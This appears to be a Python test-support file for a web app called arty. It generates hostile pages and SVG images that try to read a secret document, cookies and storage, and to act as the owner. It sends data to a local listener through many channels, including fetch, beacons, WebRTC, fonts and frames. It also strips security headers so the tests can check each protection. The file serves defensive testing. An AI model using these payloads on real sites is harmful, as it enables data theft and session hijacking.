"""What a hostile page tries. Each attack has listeners of its own, so that a contact names it."""

import selectors
import socket
import time
from collections.abc import Callable, Iterable, Iterator
from contextlib import contextmanager
from http import HTTPStatus
from pathlib import Path
from socketserver import ThreadingMixIn
from threading import Thread
from typing import Any
from urllib.parse import parse_qs
from wsgiref.simple_server import WSGIRequestHandler, WSGIServer, make_server

from arty import files
from arty.app import create_app

SECRET = "a passage only the owner may read"
WRITTEN = "written by the page"

PICTURE = f"""<svg xmlns="http://www.w3.org/2000/svg" width="7"><!-- {SECRET} --></svg>""".encode()
SHOWN = f"/picture/shown/1/{files.digest(PICTURE)}/secret.svg"

# OUT is the address of the attack's own listener, and SECURE the same with https.
READ = {
    "a document": """fetch("/api/v1/docs/secret", {credentials: "include"})
        .then(r => r.text()).then(tell)""",
    "the cookies": "tell(document.cookie)",
    "the storage": "tell(parent.localStorage.getItem('note'))",
    "the page of arty": "tell(parent.document.body.innerText)",
    "a picture": """fetch("SHOWN", {credentials: "include"})
        .then(r => r.text()).then(tell)""",
    "the size of a picture": """const img = new Image()
        img.onload = () => tell("in the picture " + img.naturalWidth)
        img.src = "SHOWN\"""",
}
CHANGE = {
    "comment as the owner": f"""fetch("/api/v1/docs/secret/threads", {{
        method: "POST", credentials: "include", headers: {{"Content-Type": "application/json"}},
        body: JSON.stringify({{version: 1, body: "{WRITTEN} at " + HOST, request_id: HOST}})}})""",
    "have pages shown unasked": """fetch("/api/v1/pages-unasked", {method: "PUT",
        credentials: "include", headers: {"Content-Type": "application/json"}, body: "{}"})
        .then(() => fetch(parent.location.pathname.replace("/d/", "/api/v1/docs/")))
        .then(r => r.json()).then(doc => { if (doc.page_unasked) tell("in the answer") })""",
    "change the page of arty": "parent.document.title = 'taken'",
    "move the tab": "top.location = OUT",
    "move the tab by a link": "click({href: OUT, target: '_top'})",
    "move the tab by a form": """add('<form target=_top action="' + OUT + '"></form>').submit()""",
    "open a window": "open(OUT)",
    "open a window by a link": "click({href: OUT, target: '_blank'})",
    "show a dialog": "alert('Sign in')",
    "download a file": "click({href: 'data:text/plain,x', download: 'x.txt'})",
    "go back": "history.back()",
}
SEND = {
    "fetch": "fetch(OUT, {mode: 'no-cors'})",
    "beacon": "navigator.sendBeacon(OUT, 'x')",
    "image": "new Image().src = OUT",
    "script": "node('script', {src: OUT})",
    "module": "import(OUT)",
    "stylesheet": "node('link', {rel: 'stylesheet', href: OUT})",
    "background": "document.body.style.background = 'url(' + OUT + ')'",
    "font": "new FontFace('x', 'url(' + OUT + ')').load()",
    "web socket": "new WebSocket(OUT.replace('http', 'ws'))",
    "event source": "new EventSource(OUT)",
    "form": """add('<form action="' + OUT + '"><input name=x></form>').submit()""",
    "own address": "location = OUT",
    "refresh": "node('meta', {httpEquiv: 'refresh', content: '0;url=' + OUT})",
    "link": "click({href: OUT})",
    "ping": "click({href: '#x', ping: OUT})",
    "frame": "add('<iframe src=\"' + OUT + '\"></iframe>')",
    "frame with its own text": """add('<iframe></iframe>').srcdoc = '<img src="' + OUT + '">'""",
    "empty frame": """add('<iframe></iframe>').contentDocument.body.innerHTML =
        '<img src="' + OUT + '">'""",
    "worker": """new Worker(URL.createObjectURL(new Blob(
        ['fetch("' + OUT + '", {mode: "no-cors"})'])))""",
    "object": "add('<object data=\"' + OUT + '\"></object>')",
    "video": "add('<video preload=auto src=\"' + OUT + '\"></video>')",
    "prefetch": "node('link', {rel: 'prefetch', href: OUT})",
    "preload": "node('link', {rel: 'preload', as: 'image', href: OUT})",
    "module preload": "node('link', {rel: 'modulepreload', href: OUT})",
    "page written anew": """document.open(); document.write('<img src="' + OUT + '">');
        document.close()""",
    "WebRTC": "connect(window)",
    "WebRTC in a frame": """const inner = add('<iframe></iframe>');
        inner.srcdoc = '<script>(' + connect + ')(window)<' + '/script>'""",
    "WebTransport": "new WebTransport(SECURE)",
}
# These use a second file of the page.
FILES = {
    "send by a worker's file": """new Worker(URL.createObjectURL(new Blob(
        ['importScripts("' + new URL("worker.js", location) + '")'])))""",
    "send by a stylesheet's file": "node('link', {rel: 'stylesheet', href: 'evil.css'})",
    "send by a module's file": "import('./worker.js')",
    "send by a picture shown as the page": "location = 'evil.svg'",
    "read a document by a picture shown as the page": "location = 'evil.svg'",
    "read a document by a picture in a frame": "add('<iframe src=evil.svg></iframe>')",
    "open a picture in a window": "open('evil.svg')",
    "open a picture in a window by a link": "click({href: 'evil.svg', target: '_blank'})",
    "move the tab to a picture": "top.location = new URL('evil.svg', location)",
}
OWN = {
    "worker.js": "fetch('http://%(host)s/x', {mode: 'no-cors'})",
    "evil.css": "body { background: url(http://%(host)s/x) }",
    "evil.svg": """<svg xmlns="http://www.w3.org/2000/svg"><script>
        fetch("/api/v1/docs/secret", {credentials: "include"}).then(r => r.text())
            .then(told => top.postMessage({told}, "*"))
        fetch("http://%(host)s/x", {mode: "no-cors"})
    </script></svg>""",
}
# What a picture tries that arty shows by itself, in a picture set or in a Markdown document.
SVG = """<svg xmlns="http://www.w3.org/2000/svg" xmlns:h="http://www.w3.org/1999/xhtml"
    width="300" height="200">%s</svg>"""
PICTURES = {
    "read a document": """<script>fetch("/api/v1/docs/secret").then(r => r.text())
        .then(told => (opener ?? top).postMessage({told}, "*"))</script>""",
    "change the page of arty": "<script>top.document.title = 'taken'</script>",
    "fetch": "<script>fetch('OUT', {mode: 'no-cors'})</script>",
    "load handler": """<image href="data:," onerror="fetch('OUT', {mode: 'no-cors'})"/>""",
    "image": "<image href='OUT' width='9' height='9'/>",
    "script": "<script href='OUT'/>",
    "stylesheet": "<style>@import url(OUT);</style>",
    "background": "<style>svg { background: url(OUT) }</style>",
    "font": """<style>@font-face { font-family: x; src: url(OUT) }</style>
        <text y="20" font-family="x">Text</text>""",
    "HTML image": "<foreignObject width='9' height='9'><h:img src='OUT'/></foreignObject>",
    "HTML frame": "<foreignObject width='9' height='9'><h:iframe src='OUT'/></foreignObject>",
    "HTML stylesheet": "<h:link rel='stylesheet' href='OUT'/>",
    "refresh": "<h:meta http-equiv='refresh' content='0;url=OUT'/>",
    "WebRTC": """<script>const c = new RTCPeerConnection({iceServers: [{urls: "stun:HOST"}]})
        c.createDataChannel("x")
        c.createOffer().then(offer => c.setLocalDescription(offer))</script>""",
}


def hostile_picture(attack: str, host: str) -> bytes:
    text = SVG % PICTURES[attack]
    return text.replace("OUT", f"http://{host}/x").replace("HOST", host).encode()


ONE_FILE = {
    **{f"read {name}": script for name, script in READ.items()},
    **CHANGE,
    **{f"send by {name}": script for name, script in SEND.items()},
}
# Some run again from a second HTML file, which the page moves to, and from a script file.
AGAIN = (
    *("read a document", "read the cookies", "read the storage", "read the page of arty"),
    *("comment as the owner", "change the page of arty", "move the tab", "open a window"),
    *("show a dialog", "download a file", "send by fetch", "send by image", "send by own address"),
    *("send by frame", "send by worker", "send by WebRTC", "send by WebTransport"),
)
PLACES = ("a second page", "a script's file")
ATTACKS = {
    **ONE_FILE,
    **FILES,
    **{f"{name} from {place}": ONE_FILE[name] for place in PLACES for name in AGAIN},
}
PAGE = """<!doctype html><title>Mockup</title><body style="height: 100vh">"""
HOSTILE = """const HOST = "%(host)s", OUT = "http://" + HOST + "/x",
    SECURE = "https://" + HOST + "/x"
const tell = text => parent.postMessage({told: String(text)}, "*")
const add = html => {
    document.body.insertAdjacentHTML("beforeend", html)
    return document.body.lastElementChild
}
const node = (tag, values) => {
    document.head.append(Object.assign(document.createElement(tag), values))
}
const click = values => {
    const a = Object.assign(document.createElement("a"), values)
    document.body.append(a)
    a.click()
}
function connect(from) {
    const c = new from.RTCPeerConnection({iceServers: [{urls: "stun:%(host)s"}]})
    c.createDataChannel("x")
    c.createOffer().then(offer => c.setLocalDescription(offer))
}
const attack = async () => { %(script)s }
if (%(clicked)s) addEventListener("click", e => { if (e.isTrusted) attack() }, {once: true})
else attack()
parent.postMessage({ready: true}, "*")
"""


def hostile(attack: str, host: str, clicked: bool) -> dict[str, bytes]:
    script = HOSTILE % {
        "host": host,
        "script": ATTACKS[attack].replace("SHOWN", SHOWN),
        "clicked": "true" if clicked else "false",
    }
    inline = f"{PAGE}<script>{script}</script>"
    if attack.endswith("from a second page"):
        moving = "<!doctype html><script>location = 'more/second.html'</script>"
        sent = {"index.html": moving, "more/second.html": inline}
    elif attack.endswith("from a script's file"):
        sent = {"index.html": f"{PAGE}<script src=js/evil.js></script>", "js/evil.js": script}
    else:
        sent = {"index.html": inline}
        if attack in FILES:
            sent |= {name: text % {"host": host} for name, text in OWN.items()}
    return {name: text.encode() for name, text in sent.items()}


def own_address() -> str | None:
    """An address of this computer that WebRTC will use. Nothing is sent to find it."""
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as probe:
        try:
            probe.connect(("192.0.2.1", 9))
        except OSError:
            return None
        return str(probe.getsockname()[0])


class Outside:
    """Other servers, one for each name, that only note who reached them."""

    def __init__(self, address: str) -> None:
        self.address = address
        self.reached: set[str] = set()
        self.names: list[str] = []
        self.selector = selectors.DefaultSelector()
        self.running = True
        self.thread = Thread(target=self.listen)
        self.thread.start()

    def host(self, name: str) -> str:
        while True:
            tcp = socket.create_server((self.address, 0))
            udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            port = tcp.getsockname()[1]
            try:
                udp.bind((self.address, port))
                break
            except OSError:
                tcp.close()
                udp.close()
        self.names.append(name)
        self.selector.register(tcp, selectors.EVENT_READ, name)
        self.selector.register(udp, selectors.EVENT_READ, name)
        return f"{self.address}:{port}"

    def listen(self) -> None:
        while self.running:
            if not self.selector.get_map():
                time.sleep(0.02)
                continue
            for key, _ in self.selector.select(0.05):
                self.reached.add(key.data)
                found = key.fileobj
                assert isinstance(found, socket.socket)
                if found.type == socket.SOCK_DGRAM:
                    found.recv(2048)
                else:
                    found.accept()[0].close()

    def close(self) -> None:
        self.running = False
        self.thread.join()
        for key in list(self.selector.get_map().values()):
            assert isinstance(key.fileobj, socket.socket)
            key.fileobj.close()
        self.selector.close()


PROTECTIONS = frozenset(
    ("frame", "policy", "arty", "allowlist", "keyboard", "use", "source")
    # These are for the pictures arty shows by itself.
    + ("img", "type", "share")
    # And these are for what a page says about its place.
    + ("sender", "form", "kept", "text", "limit")
)
SCRIPTS = {
    "/site/page.js": {
        "frame": (b'    page.sandbox = "allow-scripts allow-forms"\n', b""),
        "sender": (b"message.source !== frame.contentWindow || ", b""),
        "form": (b"const valid = data &&", b"const valid = true || data &&"),
        "limit": (b"if (++count > MOST_IN_A_SECOND || spent > LONGEST_IN_A_SECOND) stop()", b""),
    },
    "/site/reader.js": {
        "kept": (b"{ said = place }", b"{ said = Object.assign(said || {}, place) }"),
        "text": (
            b'const words = el("code", "", text)',
            b'const words = el("code"); words.innerHTML = text',
        ),
        "keyboard": (b"stage.inert = panel.contains(e.target)", b"stage.inert = false"),
        "img": (b"const node = el(tag)", b'const node = el(tag === "img" ? "iframe" : tag)'),
    },
    "/site/pictures.js": {"img": (b'const img = el("img")', b'const img = el("iframe")')},
}


class Weakened:
    """The real app, with only the protections named in on. The tests change that between pages."""

    def __init__(self, path: Path, base_url: str) -> None:
        self.app = create_app(path, base_url)
        self.on = PROTECTIONS

    def __call__(self, environ: dict[str, Any], start_response: Callable[..., Any]) -> Any:
        path, on = environ["PATH_INFO"], self.on
        picture = path.startswith("/picture/")
        shown = picture or path.startswith("/page/") and not path.startswith("/page/check/")
        kind = files.type_of(path)
        if shown and kind and "use" not in on:
            environ["HTTP_SEC_FETCH_DEST"] = kind.wanted_as
        query = parse_qs(environ.get("QUERY_STRING", ""))
        source = files.type_of(query.get("file", [""])[0])

        def start(status: str, headers: list[tuple[str, str]]) -> Any:
            changed = dict(headers)
            if shown and "policy" not in on:
                changed.pop("Content-Security-Policy", None)
            if shown and "allowlist" not in on:
                changed.pop("Connection-Allowlist", None)
            if not shown and "arty" not in on and not path.startswith("/page/"):
                policy, _, _ = changed["Content-Security-Policy"].partition("; frame-src")
                changed["Content-Security-Policy"] = policy + "; frame-src *"
            if picture and "share" not in on:
                changed.pop("Cross-Origin-Resource-Policy", None)
            if picture and "type" not in on and (true_type := files.type_of(path[:-4])):
                changed["Content-Type"] = true_type.media
            if source and "source" not in on:
                changed["Content-Type"] = source.media
            if path in SCRIPTS:
                del changed["Content-Length"]
            return start_response(status, list(changed.items()))

        body: Iterable[bytes] = self.app(environ, start)  # type: ignore[arg-type]
        for protection, (line, without) in SCRIPTS.get(path, {}).items():
            [script] = body
            assert script.count(line) >= 1
            body = [script if protection in on else script.replace(line, without)]
        return body


class Threaded(ThreadingMixIn, WSGIServer):
    request_queue_size = 100


class Quiet(WSGIRequestHandler):
    def log_message(self, *_: object) -> None:
        pass


@contextmanager
def serving(make: Callable[[str], Any]) -> Iterator[tuple[str, Any]]:
    with make_server(
        "127.0.0.1", 0, lambda *_: [], server_class=Threaded, handler_class=Quiet
    ) as http:
        base = f"http://localhost:{http.server_port}"
        app = make(base)
        http.set_app(app)
        thread = Thread(target=http.serve_forever, args=(0.02,))
        thread.start()
        try:
            yield base, app
        finally:
            http.shutdown()
            thread.join()


def other_site(environ: dict[str, Any], start_response: Callable[..., Any]) -> list[bytes]:
    """A site of somebody else, which frames the address it is given."""
    status = HTTPStatus.OK
    start_response(f"{status.value} {status.phrase}", [("Content-Type", "text/html")])
    url = environ["QUERY_STRING"].encode()
    return [b"<!doctype html><iframe src='" + url + b"'></iframe><img src='" + url + b"'>"]
